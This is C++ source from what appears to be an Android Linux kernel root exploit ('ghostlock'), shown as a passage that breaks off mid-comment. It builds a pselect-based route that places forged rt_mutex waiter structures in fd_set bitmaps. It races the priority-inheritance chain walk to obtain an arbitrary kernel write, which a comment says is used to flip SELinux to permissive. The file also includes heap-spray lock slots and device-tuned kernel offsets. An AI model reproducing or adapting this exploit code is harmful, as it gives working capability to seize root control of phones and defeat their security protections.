#include "route/select_stack_route.h"

#include <unistd.h>

#include <utility>

using namespace ghostlock;

namespace ghostlock::route::select_stack {
    SelectStackRoute::SelectStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SelectStackLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        /* The C version memset the whole context; zero the sets explicitly so a
   * destroy() before prepare() never tests uninitialized bits. */
        input_set.zero();
        output_set.zero();
        exception_set.zero();
        owned_input_set.zero();
        owned_output_set.zero();
        owned_exception_set.zero();
        status.code = ROUTE_RETRYABLE;
    }

    SelectStackRoute::SelectStackRoute(
        SelectStackRoute &&other) noexcept
        : race(other.race),
          request(other.request),
          profile(other.profile),
          layout(other.layout),
          input_set(other.input_set),
          output_set(other.output_set),
          exception_set(other.exception_set),
          owned_input_set(other.owned_input_set),
          owned_output_set(other.owned_output_set),
          owned_exception_set(other.owned_exception_set),
          pipe_read(std::move(other.pipe_read)),
          pipe_write(std::move(other.pipe_write)),
          block(std::move(other.block)),
          high_read(std::move(other.high_read)),
          block_borrows_pipe(other.block_borrows_pipe),
          selected_fds_installed(other.selected_fds_installed),
          consumer_stuck(other.consumer_stuck),
          calls(other.calls),
          successes(other.successes),
          select_result(other.select_result),
          select_errno(other.select_errno),
          status(other.status) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = other.stdio_backup[fd];
        }
    }

    int32_t SelectStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

    void SelectStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0;
                 i < 2000 && race->consumer_inflight.load() != 0;
                 i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SelectStackRoute::retain_for_process_lifetime() noexcept {
        /* A stuck consumer may still walk these descriptors, so none of them may be
   * closed: hand every owner's descriptor to the process lifetime. */
        (void) high_read.release_to_process_lifetime("pselect consumer stuck");
        if (!block_borrows_pipe) {
            (void) block.release_to_process_lifetime("pselect consumer stuck");
        }
        (void) pipe_read.release_to_process_lifetime("pselect consumer stuck");
        (void) pipe_write.release_to_process_lifetime("pselect consumer stuck");
        /* The dup2-installed descriptors stay open as well: selected_fds_installed
   * remains set and nothing below closes them. */
    }

    void SelectStackRoute::destroy() noexcept {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid())
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd));
        }
        if (consumer_stuck) {
            (void) fail(34, select_errno);
            status.code = ROUTE_DIRTY_FAILURE;
            retain_for_process_lifetime();
            return;
        }
        if (selected_fds_installed) {
            for (int32_t fd = 3; fd < PSELECT_ROUTE_NFDS; fd++) {
                if (owned_input_set.test(fd) || owned_output_set.test(fd) ||
                    owned_exception_set.test(fd)) {
                    /* The fd number may also be owned by the pipe/timerfd members: drop
         * that owner before closing so nothing is closed twice. */
                    if (pipe_read.get() == fd) (void) pipe_read.release();
                    if (pipe_write.get() == fd) (void) pipe_write.release();
                    if (block.get() == fd) (void) block.release();
                    if (high_read.get() == fd) (void) high_read.release();
                    close(fd);
                }
            }
            selected_fds_installed = 0;
        }
        high_read.reset();
        if (!block_borrows_pipe) block.reset();
        pipe_read.reset();
        pipe_write.reset();
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }
} // namespace ghostlock::route::select_stack

#if defined(__ANDROID__)
#include "common.h"

#include <array>
#include <ctime>
#include <iterator>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <sys/timerfd.h>

#include "kernel/target.h"
#include "profile/accessors.hpp"
#include "session/exploit_session.hpp"

/* The two Multicast stamp buffers intentionally remain dynamic stack frames.
 * Their layout/order is device-verified and must not become heap-backed STL. */
#if defined(__clang__)
#pragma clang diagnostic ignored "-Wvla-cxx-extension"
#endif

#include "route/route_lifecycle.hpp"
#include "route/select_stack_route.h"
#include "route/route_policy.hpp"
#include "race/threads.hpp"
#include "race/walk_replay.hpp"
#include "route/tcp_zerocopy_route.h"
#include "support/trial_log.hpp"

using namespace ghostlock;

namespace ghostlock::route {
    /* Optional distinct targets for the two erased nodes (slide scanning). */
    uintptr_t g_slide_tree_target = 0;
    uintptr_t g_slide_pi_target = 0;

    namespace {
        /* pass6, crash #11: each armed walk dirties one 0x40 slot of the
         * fake-lock area on the sprayed payload page (spinlock+tree+owner).
         * Reusing a dirty slot makes the next walk retry-spin on a locked
         * spinlock and wedge the boot (measured: W2-fail runs burned ~128
         * slot-uses over 64 slots), so the rotation must never wrap within a
         * run. Exhausting the budget fails the route cleanly; the stage retry
         * relaunches instead. */
        std::atomic<int> g_lockzero_slots{0};
        constexpr int kLockzeroBudget = 44;

        /* pass6.1: bounded zero-check attempts per deposit (fail-closed after). */
        constexpr int kLockSlotZeroAttempts = 4;

        /* Fresh lock slot per armed walk (see attack::spray_lock_slot). The
         * rotation counter is process-wide; the budget gate above keeps it
         * under kSprayLockSlotRotation. */
        uintptr_t next_lock_slot(uintptr_t page_base) noexcept {
            static uint32_t slot = 0;
            g_lockzero_slots.fetch_add(1, std::memory_order_relaxed);
            return attack::spray_lock_slot(page_base, slot++);
        }
    }

    /* pass3, crash #9 (marble / 5.10.236): the page-reclaim handshake can leave
     * the leaked page's base holding mm-template residue instead of the spray's
     * zeroed rt_mutex (VM-measured: stamps absent; base holds the template). The
     * walk's rt_mutex_top_waiter then reads a nonzero rb_leftmost (observed
     * 0xc00) and the BUG_ON(w->lock != lock) deref panics in
     * rt_mutex_adjust_prio_chain. That originally defaulted the fake-lock target
     * to empty_zero_page (all-zero by definition). pass6, crash #11: the zero
     * page is the userspace zero-fill source page - waiter-node bytes landing
     * there poison every freshly faulted .bss/.data page system-wide - so the
     * lock backing is now a fresh slot of the sprayed page's lock area
     * (attack::spray_lock_slot: +0x2000, clear of the mm-template residue zone
     * at the base and of every payload stamp). GL_SEL_LOCKZERO=0 (or off/no)
     * restores the legacy fixed spray-page target (fake_lock) for debugging;
     * otherwise the slot area is used whenever the profile opts in. */
    bool lockzero_target_enabled() noexcept {
        if (const char *ov = getenv("GL_SEL_LOCKZERO")) {
            return ov[0] != '0' && ov[0] != 'f' && ov[0] != 'F' &&
                   ov[0] != 'n' && ov[0] != 'N';
        }
        /* A profile without the field resolves to the image base itself
         * (offset 0 = _text, code, not the zero page): treat it as absent and
         * keep the legacy spray target instead of planting a lock there. */
        return ghostlock::profile::empty_zero_page() >
               ghostlock::kernel::KIMAGE_TEXT_BASE;
    }

    bool lockzero_exhausted() noexcept {
        return lockzero_target_enabled() &&
               g_lockzero_slots.load(std::memory_order_relaxed) >= kLockzeroBudget;
    }

    static double fops_elapsed_ms(struct timespec *ref) {
        return runtime_time::runtime_elapsed_ms(ref);
    }

    } // namespace ghostlock::route


namespace ghostlock::route {
    /* Public compatibility entry: lifecycle is now explicitly ordered while the
 * common route dispatcher remains scheduled for S14. */
    static uint32_t route_delay_usec(const select_stack::SelectStackRoute *context,
                                int32_t attempt) {
        if (!context->layout.compact_waiter.value_or(0)) {
            (void) attempt;
            /* Let select establish its frame and stamp the crafted waiter before
         * the PI walk fires. */
            return context->profile.select_enter_delay_us();
        }
        /* Compact retry walks a delay ladder (U01/SELECT-01, mirroring the
     * upstream 50d2b72 candidate list); the profile's enter delay seeds the
     * first attempt. The ladder stays native-side until a Select device can
     * validate a schema extension. */
        const uint32_t seed = context->profile.select_enter_delay_us();
        static constexpr std::array<uint32_t, 8> delays = {
            50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
        };
        const uint32_t ladder = delays[static_cast<size_t>((attempt - 1) % 8)];
        return attempt == 1 && seed != 0 ? seed : ladder;
    }

    void fdset_put_word(fd_set *set, int32_t word, uint64_t value) {
        unsigned long *bits = reinterpret_cast<unsigned long *>(set);
        bits[word] = static_cast<unsigned long>(value);
    }

    uint64_t fdset_get_word(const fd_set *set, int32_t word) {
        const unsigned long *bits = reinterpret_cast<const unsigned long *>(set);
        return bits[word];
    }

    static int32_t pselect_words_per_set(void) {
        int32_t bits_per_word = static_cast<int32_t>(8 * sizeof(unsigned long));
        return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
    }

    static int32_t pselect_put_global_word(
        fd_set *in, fd_set *out, fd_set *ex, int32_t words_per_set,
        int32_t global_word, uint64_t value) {
        if (global_word < 0) {
            return 0;
        }

        int32_t set_idx = global_word / words_per_set;
        int32_t word_idx = global_word % words_per_set;
        switch (set_idx) {
            case 0:
                fdset_put_word(in, word_idx, value);
                return 1;
            case 1:
                fdset_put_word(out, word_idx, value);
                return 1;
            case 2:
                fdset_put_word(ex, word_idx, value);
                return 1;
            default:
                return 0;
        }
    }

    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {
        return session::g_exploit_session.profile.loaded()
                   ? context->layout.waiter_shift.value_or(0)
                   : kernel::PSELECT_WAITER_WORD_SHIFT;
    }

    /* pass13 (PREWALK-CANARY): placement failure is now FATAL - returns -1 and
     * both callers abort the deposit. Previously warn-only left the fd_set
     * incomplete while the walk was still invited: the one audited path where
     * a route-setup failure could reach the invite without an abort. */
    static int32_t pselect_put_waiter_word(
        select_stack::SelectStackRoute *context, int32_t words_per_set,
        int32_t waiter_word, uint64_t value, const char *name) {
        int32_t global_word = pselect_waiter_shift(context) + waiter_word;
        int32_t placed = pselect_put_global_word(
            context->input_set.raw(), context->output_set.raw(),
            context->exception_set.raw(),
            words_per_set, global_word, value);
        if (!placed) {
            pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
                       "words_per_set=%d nfds=%d\n",
                       name, waiter_word, global_word, words_per_set,
                       PSELECT_ROUTE_NFDS);
            return -1;
        }
        return 0;
    }

    static void open_selected_fds(
        fd_set *in, fd_set *out, fd_set *ex, int32_t read_fd, int32_t write_fd) {
        /* every bit lands on the read end so select/pselect parks the full window */
        (void) write_fd;
        int32_t high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
        if (high_read < 0) {
            pr_warning("pselect F_DUPFD read errno=%d\n", errno);
            return;
        }
        for (int32_t fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
            if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
                dup2(high_read, fd);
            }
        }
        close(high_read);
        dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
        FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
    }

    static std::array<int32_t, 3> standard_io_backup = {-1, -1, -1};

    void reserve_standard_io(void) {
        for (int32_t fd = 0; fd < static_cast<int32_t>(standard_io_backup.size()); fd++) {
            if (standard_io_backup[static_cast<size_t>(fd)] >= 0) continue;
            int32_t backup = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 64);
            if (backup < 0) {
                pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
            } else {
                standard_io_backup[static_cast<size_t>(fd)] = backup;
            }
        }
    }

    static void restore_standard_io(const std::array<support::BorrowedFd, 3> &backup) {
        for (size_t fd = 0; fd < backup.size(); fd++) {
            if (!backup[fd].valid()) continue;
            dup2(backup[fd].get(), static_cast<int32_t>(fd));
        }
    }

    /* pass5: classify every address the walk will dereference as a store
     * target or node pointer before a single word reaches the fd_set. The
     * verdicts match the backend funnels (same session.write_proof), so a
     * stale/reclaimed fake_right, an out-of-span task/lock or an unproven
     * direct-map target aborts here: no deposit, no pselect, no kernel
     * store. Returns 0 for a clean deposit, -1 on abort (mode=abort logged
     * per word; every word is checked so the write map stays complete). */
    static int32_t check_deposit_word(const char *name, uint64_t value) {
        const auto verdict = session::g_exploit_session.classify_write(
            static_cast<uintptr_t>(value), sizeof(uint64_t),
            session::g_exploit_session.write_proof);
        pr_info("pselect deposit_check name=%s va=%016zx len=%zu class=%s mode=%s\n",
                name, (size_t) value, sizeof(uint64_t), verdict.klass,
                verdict.allowed ? "allow" : "reject");
        if (!verdict.allowed) {
            pr_warning("pselect deposit_check mode=abort va=%016zx class=%s "
                       "reason=%s name=%s\n",
                       (size_t) value, verdict.klass, verdict.reason, name);
            return -1;
        }
        return 0;
    }

    static int32_t select_stack_build_fdsets(select_stack::SelectStackRoute *context) {
        support::trial_stage("deposit_begin");
        select_stack::FdSet *in = &context->input_set;
        select_stack::FdSet *out = &context->output_set;
        select_stack::FdSet *ex = &context->exception_set;
        const memory::WriteRequest *request = context->request;
        in->zero();
        out->zero();
        ex->zero();

        int32_t words_per_set = pselect_words_per_set();
        int32_t compact = context->layout.compact_waiter.value_or(0);

        /* pass6, crash #11 (marble / 5.10.236): the lock backing is a fresh
         * slot of the sprayed payload page's lock area (attack::spray_lock_slot,
         * +0x2000: clear of the mm-template residue zone at the page base,
         * crash #9, and of every payload stamp of both layouts). The former
         * empty_zero_page slots poisoned the userspace zero-fill source page:
         * after the race, every freshly faulted .bss/.data page received
         * waiter-node bytes instead of zeros and loader init died system-wide.
         * fail closed on the pass4 pattern: if the candidate slot falls outside
         * the sprayed span, fall back to the legacy fixed spray stamp and report
         * (mode=guard, not fatal) instead of planting a lock the walk cannot
         * map. W1 flip semantics are untouched: the byte0 store target words
         * (tree_left/pi_left = request->target) keep their values. */
        const auto img_span = profile::detected_image_span();
        bool lockslot_ok = lockzero_target_enabled();
        uintptr_t lockslot = 0;
        const uintptr_t sbase = session::g_exploit_session.heap.current.base;
        /* pass13 (PREWALK-CANARY): the active landing delta derives from the
         * heap fields (fake_w0 = base + delta + W0_OFF). Hoisted out of the
         * armed-slot block (single source, same formula) so the pre-walk
         * canary below uses the identical delta in guard/spray mode too;
         * zerocheck behavior is bit-identical. */
        const long long plant_delta =
                static_cast<long long>(
                        session::g_exploit_session.heap.current.fake_w0 -
                        sbase) -
                static_cast<long long>(kernel::W0_OFF);
        if (lockslot_ok) {
            /* pass6.1, trial-1 H1: zero-check every candidate slot's payload
             * source windows before it is deposited (the kernel-side landing is
             * per-4K-page and unverified - DIAGNOSIS6.md §2). Nonzero =>
             * `lock_slot_zerocheck=fail off=<slot-relative byte>` and the next
             * fresh slot; bounded attempts, then a fail-closed abort - never
             * proceed with a non-zero slot. */
            uintptr_t last_slot = 0;
            /* pass13: the last rejected candidate's observed word (0 when the
             * rejection was unmapped) - names the exhausted-attempt evidence
             * on the mandated CANARY line below. */
            uint64_t last_got_word = 0;
            /* pass6.5/6.6 (DIAGNOSIS10 §3, DIAGNOSIS11 §3): the slot window
             * carries the planted rt_mutex header + canary tail and must
             * MATCH the plant image (the old zero-window contract is
             * superseded). The expected image comes from the same builder the
             * planter used, and the canary surface is verified field-precisely. */
            const unsigned char *pbuf =
                    session::g_exploit_session.heap.skb_buffer.get();
            /* pass7.4 (DIAGNOSIS19 §4): the slot->index inverse and the
             * index->{slot,node} VA pair come from attack::slot_index /
             * attack::slot_geometry - the planter's single geometry authority
             * (support/util.cpp prepare_skb_payload) - so the verified window
             * and the planted bytes are derived by ONE formula. */
            const auto plant_spec_for =
                    [sbase, plant_delta](std::uintptr_t lock_va,
                                         std::uintptr_t node_va) {
                /* pass6.7 (DIAGNOSIS12 §6): the legacy page-base lock's
                 * header points at the W0 waiter (the planter writes
                 * legacy_header{fake_w0}); the verifier must expect the SAME
                 * node or it compares 0 against fake_w0 and aborts every
                 * attempt at the byte the two disagree on (the pass6.6
                 * PLANT_RECYCLED field=lock_header off=3721 class). */
                const std::uintptr_t header_node =
                        node_va != 0
                                ? node_va
                                : session::g_exploit_session.heap.current
                                          .fake_w0;
                return memory::RtMutexPlantSpec{
                        sbase, lock_va, node_va, header_node,
                        static_cast<uintptr_t>(
                                ghostlock::profile::slide_init_task()),
                        memory::kRtMutexSentinelPrio,
                        plant_delta};
            };
            const auto check_plant = [pbuf](const memory::RtMutexPlantSpec &spec) {
                memory::RtMutexPlantCheck chk{0, "ok", true};
                for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
                    chk = memory::check_rt_mutex_plant(
                            {reinterpret_cast<const std::byte *>(pbuf) +
                                     c * attack::kPayloadChunkSize,
                             attack::kPayloadChunkSize},
                            spec);
                    if (!chk.ok) return chk;
                }
                return chk;
            };
            const auto pick = attack::pick_lock_slot(
                [&]() -> uintptr_t { return next_lock_slot(sbase); },
                [&](std::uintptr_t slot) -> std::size_t {
                    const std::uintptr_t node =
                            attack::slot_geometry(sbase,
                                                 attack::slot_index(sbase, slot))
                                    .node_va;
                    const memory::RtMutexPlantCheck chk =
                            check_plant(plant_spec_for(slot, node));
                    return chk.ok ? attack::kSlotZeroOk : chk.off;
                },
                [&last_slot, &last_got_word](std::uintptr_t slot,
                                             std::size_t bad_off) {
                    last_slot = slot;
                    if (bad_off == attack::kSlotZeroUnknown) {
                        pr_warning("pselect lock_slot_zerocheck=fail off=unmapped "
                                   "slot=%016zx\n",
                                   (size_t) slot);
                    } else {
                        pr_warning("pselect lock_slot_zerocheck=fail off=%zu "
                                   "slot=%016zx\n",
                                   bad_off, (size_t) slot);
                        /* pass13 (PREWALK-CANARY): name the rejected word on an
                         * auxiliary detail line - night-1 burned four rejects
                         * whose mismatched words were recycled-slab size fields
                         * (0x2040/0x2080/0x20c0/0x2100) with no classification
                         * token anywhere. Additive only: the rotation behavior
                         * and the existing keys are untouched. Both chunk
                         * copies carry identical local bytes (SKB_FRAG_BIAS=0),
                         * so copy 0 at the chunk-local offset is representative. */
                        const unsigned char *cpbuf =
                                session::g_exploit_session.heap.skb_buffer.get();
                        if (cpbuf != nullptr &&
                            bad_off + 8 <= kernel::SKB_SEND_SIZE) {
                            uint64_t got = 0;
                            std::memcpy(&got, cpbuf + bad_off, sizeof(got));
                            last_got_word = got;
                            pr_warning("CANARY detail reason=slot_recycled "
                                       "why=zerocheck-reject slot=%016zx "
                                       "off=%zu got=%016llx signature=%s\n",
                                       (size_t) slot, bad_off,
                                       (unsigned long long) got,
                                       walkreplay::canary_word_recycled(got)
                                               ? "recycled-even-size-residue"
                                               : "plant-mismatch");
                        }
                    }
                },
                kLockSlotZeroAttempts);
            /* pass6.2 (owner addendum item 4): dump the full 4KB source window
             * that maps to the slot region under BOTH landing conventions, so
             * post-run analysis can compare exactly what the kernel should have
             * received (a landing miss is then inferable from this side). */
            {
                const unsigned char *pbuf =
                        session::g_exploit_session.heap.skb_buffer.get();
                if (pbuf != nullptr) {
                    constexpr std::size_t kSlotPage = 0x1000;
                    const long long deltas[2] = {attack::kPayloadDeltaSelect,
                                                 attack::kPayloadDeltaTcp};
                    const char *tags[2] = {"slot_src_conv_select",
                                           "slot_src_conv_tcp"};
                    for (int d = 0; d < 2; d++) {
                        const long long off =
                                static_cast<long long>(
                                        attack::kSprayLockAreaBase) -
                                deltas[d];
                        if (off >= 0 &&
                            static_cast<unsigned long long>(off) + kSlotPage <=
                                    kernel::SKB_SEND_SIZE) {
                            support::trial_hexmap(
                                tags[d], static_cast<std::size_t>(off),
                                pbuf + static_cast<std::size_t>(off), kSlotPage);
                        }
                    }
                }
            }
            support::trial_stage("lockslot_zerocheck_done");
            if (!pick.ok) {
                /* pass13 (PREWALK-CANARY): the exhaustion abort now carries the
                 * mandated classification line (reason=slot_recycled); the
                 * per-reject detail lines above already named each offending
                 * word. The abort itself (fail(37) via prepare/execute) is
                 * unchanged - the walk is never invited. */
                walkreplay::CanaryVerdict cv{};
                cv.ok = false;
                cv.reason = walkreplay::CanaryReason::SlotRecycled;
                cv.why = "zerocheck-exhausted";
                cv.got = last_got_word;
                char canary_line[walkreplay::kCanaryStampCap];
                (void) walkreplay::canary_stamp_line(
                        canary_line, sizeof(canary_line), cv, sbase,
                        img_span.hi);
                pr_info("%s\n", canary_line);
                pr_warning("pselect deposit_check mode=abort va=%016zx "
                           "class=sprayed reason=lock-slot-nonzero name=lock\n",
                           (size_t) last_slot);
                return -1;
            }
            lockslot = pick.slot;
            pr_info("pselect lock_slot_zerocheck=ok slot=%016zx\n",
                    (size_t) lockslot);
            /* pass6.5/6.6 step 3 (DIAGNOSIS10 §4, DIAGNOSIS11 §3): post-plant
             * integrity re-read before the trigger is armed. The composite
             * check covers the lock header (+ canary tail), the planted node
             * and the WHOLE canary surface, field-precisely; any mismatch
             * aborts the attempt with PLANT_RECYCLED instead of triggering
             * into garbage. The kernel-side copies (page recycling, the
             * pselect frame) have no in-code readback - that blind spot is
             * documented (DIAGNOSIS11 §2.4), this closes the readable half. */
            {
                const std::uintptr_t node_va =
                        attack::slot_geometry(sbase,
                                             attack::slot_index(sbase, lockslot))
                                .node_va;
                const memory::RtMutexPlantCheck chk =
                        check_plant(plant_spec_for(lockslot, node_va));
                if (!chk.ok) {
                    pr_warning("PLANT_RECYCLED field=%s lock=%016zx "
                               "off=%zu\n",
                               chk.field, (size_t) lockslot, chk.off);
                    pr_warning("pselect deposit_check mode=abort va=%016zx "
                               "class=sprayed reason=plant-recycled "
                               "name=lock\n",
                               (size_t) lockslot);
                    return -1;
                }
                /* pass7.4 (DIAGNOSIS19 §4): the header->node identity assert -
                 * the exact 8-byte words the walk descends through must equal
                 * the single-source geometry: rb_root.rb_node == the node VA
                 * planted for THIS slot and rb_leftmost == 0 (the pass6.7
                 * empty-cache contract). Fail closed like the zerocheck above;
                 * this is the last host-side moment before the trigger arms. */
                if (pbuf != nullptr) {
                    const std::size_t hdr_off =
                            memory::rt_mutex_plant_buf_off(lockslot, sbase,
                                                          plant_delta);
                    std::uint64_t root_word = 0;
                    std::uint64_t leftmost_word = 0;
                    if (hdr_off + memory::kRtMutexHeaderBytes <=
                                    attack::kPayloadChunkSize) {
                        std::memcpy(&root_word, pbuf + hdr_off + 0x08, 8);
                        std::memcpy(&leftmost_word, pbuf + hdr_off + 0x10, 8);
                    }
                    if (root_word != node_va || leftmost_word != 0) {
                        pr_warning("pselect header_node_assert=fail "
                                   "slot=%016zx root=%016zx expect=%016zx "
                                   "leftmost=%016zx off=%zu\n",
                                   (size_t) lockslot, (size_t) root_word,
                                   (size_t) node_va, (size_t) leftmost_word,
                                   hdr_off);
                        return -1;
                    }
                }
                /* the legacy page-base lock (multicast/TCP/fallback) keeps
                 * its header; its node is the separately stamped W0 waiter
                 * (byte-untouched), so only the header + canaries verify. */
                const memory::RtMutexPlantCheck lchk = check_plant(
                        plant_spec_for(
                                session::g_exploit_session.heap.current
                                        .fake_lock,
                                0));
                if (!lchk.ok) {
                    pr_warning("PLANT_RECYCLED field=%s lock=%016zx "
                               "off=%zu\n",
                               lchk.field,
                               (size_t) session::g_exploit_session.heap.current
                                       .fake_lock,
                               lchk.off);
                    pr_warning("pselect deposit_check mode=abort va=%016zx "
                               "class=sprayed reason=plant-recycled "
                               "name=lock\n",
                               (size_t) lockslot);
                    return -1;
                }
                /* the exact 8-byte values the walk will read at the lock */
                pr_info("STAGE:RTMXHDR plant_page=%016zx root=%016zx "
                        "leftmost=%016zx owner=0 wait_lock=0 t=%lldus\n",
                        (size_t) lockslot, (size_t) node_va, (size_t) node_va,
                        support::trial_now_us());
            }
            if (lockslot < sbase ||
                lockslot > sbase + kernel::SKB_SEND_SIZE -
                                   attack::kSprayLockSlotSpan) {
                /* Same warning shape as the pass4 span guard (keys preserved;
                 * zero=/span= now describe the slot candidate and the sprayed
                 * page span). */
                pr_warning("pselect lock_target mode=guard zero=%016zx "
                           "span=[%016zx,%016zx) outside sprayed page; "
                           "using fake_lock\n",
                           (size_t) lockslot, (size_t) sbase,
                           (size_t) (sbase + kernel::SKB_SEND_SIZE));
                lockslot_ok = false;
            }
        }
        const uintptr_t lock_word =
                lockslot_ok
                    ? lockslot
                    : session::g_exploit_session.heap.current.fake_lock;
        /* pass6.6 (DIAGNOSIS11 §4): stash the armed plant identity for the
         * consumer's atomic-arm re-read and the ARM_TIMING deltas. Static
         * plant data - never part of the guard comparison set. */
        {
            /* pass7.4 (DIAGNOSIS19 §4): same single-source geometry as the
             * planter and the zerocheck above (attack::slot_geometry). */
            const uintptr_t stash_node =
                    (lockslot_ok && lockslot != 0)
                            ? attack::slot_geometry(
                                      sbase, attack::slot_index(sbase, lockslot))
                                      .node_va
                            : 0;
            /* pass7.4 (DIAGNOSIS19 §4): eager durable record of the walk's
             * wake-target inputs BEFORE the trigger arms - the lock VA whose
             * header the [703]/[704] resolution runs through (rtmutex.c), the
             * planted task word every stamped node/deposit carries
             * (slide_init_task()), the boot slide delta and the stamped node
             * VA. Trial 73 compares these against the kernel-side outcome;
             * see DIAGNOSIS19 §6. */
            pr_info("WAKETASK va=%016zx task=%016zx slide_delta=%016llx "
                    "node=%016zx\n",
                    (size_t) lock_word,
                    (size_t) ghostlock::profile::slide_init_task(),
                    (unsigned long long)(session::g_exploit_session.addresses
                                                 .phys_load() -
                                         session::g_exploit_session.addresses
                                                 .phys_offset),
                    (size_t) stash_node);
            context->race->armed_lock_slot.store(lock_word);
            context->race->armed_lock_node.store(stash_node);
            context->race->armed_deposit_us.store(support::trial_now_us());
        }

        struct pselect_waiter_word {
            int32_t word;
            uint64_t value;
            const char *name;
        };

        if (compact) {
            /* 6.1 compact write route (Root-My-Pixel-Payloads src/61/fops.c): tree/pi parents carry
         * the write value, children the write target; waiter->task is the
         * payload fake_task (planted fields for the PI walk). */
            /* Word 10 lands on 0x40. The split waiter packs wake_state and prio
             * there. A flat 5.10 waiter carries prio alone, or the packed value
             * fails the erase's prio > 120 gate. */
            const bool split_waiter = context->profile.waiter_prio_offset(
                                              kernel::FAKE_WAITER_PRIO_OFF_SPLIT) ==
                                      kernel::FAKE_WAITER_PRIO_OFF_SPLIT;
            const uint64_t prio_word =
                    select_stack::compact_prio_word(split_waiter, kernel::FAKE_WAITER_PRIO);
            /* 5.10's flat waiter swaps the 6.1 field order (lock@0x30, task@0x38,
             * prio@0x40), so word8 carries the fake lock the chain walk dequeues
             * through and word9 must be a REAL task_struct for the post-erase
             * wake_up_process(top_waiter->task) — init_task (swapper) is already
             * running, making the wake a no-op instead of a fake-pointer walk. */
            const uintptr_t task_field = split_waiter
                                             ? session::g_exploit_session.heap.current.fake_task
                                             : ghostlock::profile::slide_init_task();
            /* pass4, crash #10: the lockzero target used to resolve through
             * data_alias() into the detected image span (unmapped raw image VA
             * => mode=guard fallback). pass6 replaces the zero-page backing
             * entirely; the alias resolution survives only in the write
             * guard's zero-page hard-reject class (ExploitSession::
             * classify_write). */
            struct pselect_waiter_word words[] = {
                /* UPSTREAM layout, execution-verified against the exact
                 * v5.10.136 lib/rbtree.c in /tmp/rbtest: pc=VALUE, right=0,
                 * left=TARGET makes rb_erase_cached store *(TARGET)=VALUE
                 * (byte0 of the page+0x100 value is 0x00 -> enforcing
                 * permissive) plus a harmless *(VALUE+8)=TARGET in-page.
                 * The pc=TARGET-8 variant adds a *(VALUE)=TARGET-8 store that
                 * corrupts init_cred on W2 - rejected. */
                {2, (session::g_exploit_session.heap.current.fake_right), "tree_pc"},
                {3, 0, "tree_right"},
                {4, (g_slide_tree_target ? g_slide_tree_target : request->target), "tree_left"},
                {5, (session::g_exploit_session.heap.current.fake_right), "pi_pc"},
                {6, 0, "pi_right"},
                {7, (g_slide_pi_target ? g_slide_pi_target : request->target), "pi_left"},
                /* 5.10 struct rt_mutex_waiter (source-verified): task@+0x30,
                 * lock@+0x38, prio@+0x40 (matches the deposit's 0x8c there).
                 * The chain walk's line 584 takes raw_spin_trylock(
                 * &waiter->lock): +0x38 MUST hold the zeroed fake-lock area,
                 * or the walk retry-spins on a garbage spinlock (VM-measured
                 * with init_task in the slot) and exits without erasing. The
                 * +0x30 task slot is not read on this path. */
                {8, task_field, "task"},
                /* pass6, crash #11: waiter->lock points at a fresh 0x40 slot
                 * of the sprayed page's lock area (+0x2000, see
                 * attack::spray_lock_slot), advancing per route invocation.
                 * Each walk leaves the lock acquired and its dead stack node
                 * enqueued in the tree (spinlock=VALUE at +0, tree at +8), so
                 * reusing the slot makes the next walk spin on a locked
                 * spinlock and traverse a dead node (VM: spin; device: watchdog
                 * reboot during W2). The area is zeroed spray (memset in
                 * prepare_skb_payload): trylock succeeds, the waiters tree reads
                 * empty, owner reads NULL - the walk proceeds to the erase and
                 * its in-lock enqueue writes land in our own page, NOT in
                 * empty_zero_page (the crash #11 zero-fill poisoning). Fresh
                 * slot per route: budget fail-closed below the 64-slot
                 * rotation. */
                {9, lock_word, "lock"},
                {10, prio_word, "wake_prio"},
                {11, 0, "deadline"},
                {12, 0, "ww_ctx"},
            };
            /* pass5: check every address-bearing word (both erase arms, the
             * task pointer and the lock slot) before any of it is deposited. */
            int32_t bad = 0;
            bad |= check_deposit_word("tree_pc", words[0].value);
            bad |= check_deposit_word("tree_left", words[2].value);
            bad |= check_deposit_word("pi_pc", words[3].value);
            bad |= check_deposit_word("pi_left", words[5].value);
            bad |= check_deposit_word("task", words[6].value);
            bad |= check_deposit_word("lock", words[7].value);
            if (bad) return -1;
            for (size_t i = 0; i < std::size(words); i++) {
                struct pselect_waiter_word *w = &words[i];
                /* pass13: unplaceable word aborts the deposit (fail closed). */
                if (pselect_put_waiter_word(context, words_per_set,
                                            w->word, w->value, w->name) != 0) {
                    return -1;
                }
            }
            /* pass3, crash #9 instrumentation: dump the exact lock target and
             * write words placed in the fd_set so a device run confirms the
             * fix from logs alone. pass6, crash #11: mode=slot is the new
             * default (fresh slot of the sprayed page's lock area, all-zero
             * spray; the walk reads rb_leftmost=0 -> NULL, no BUG_ON deref, and
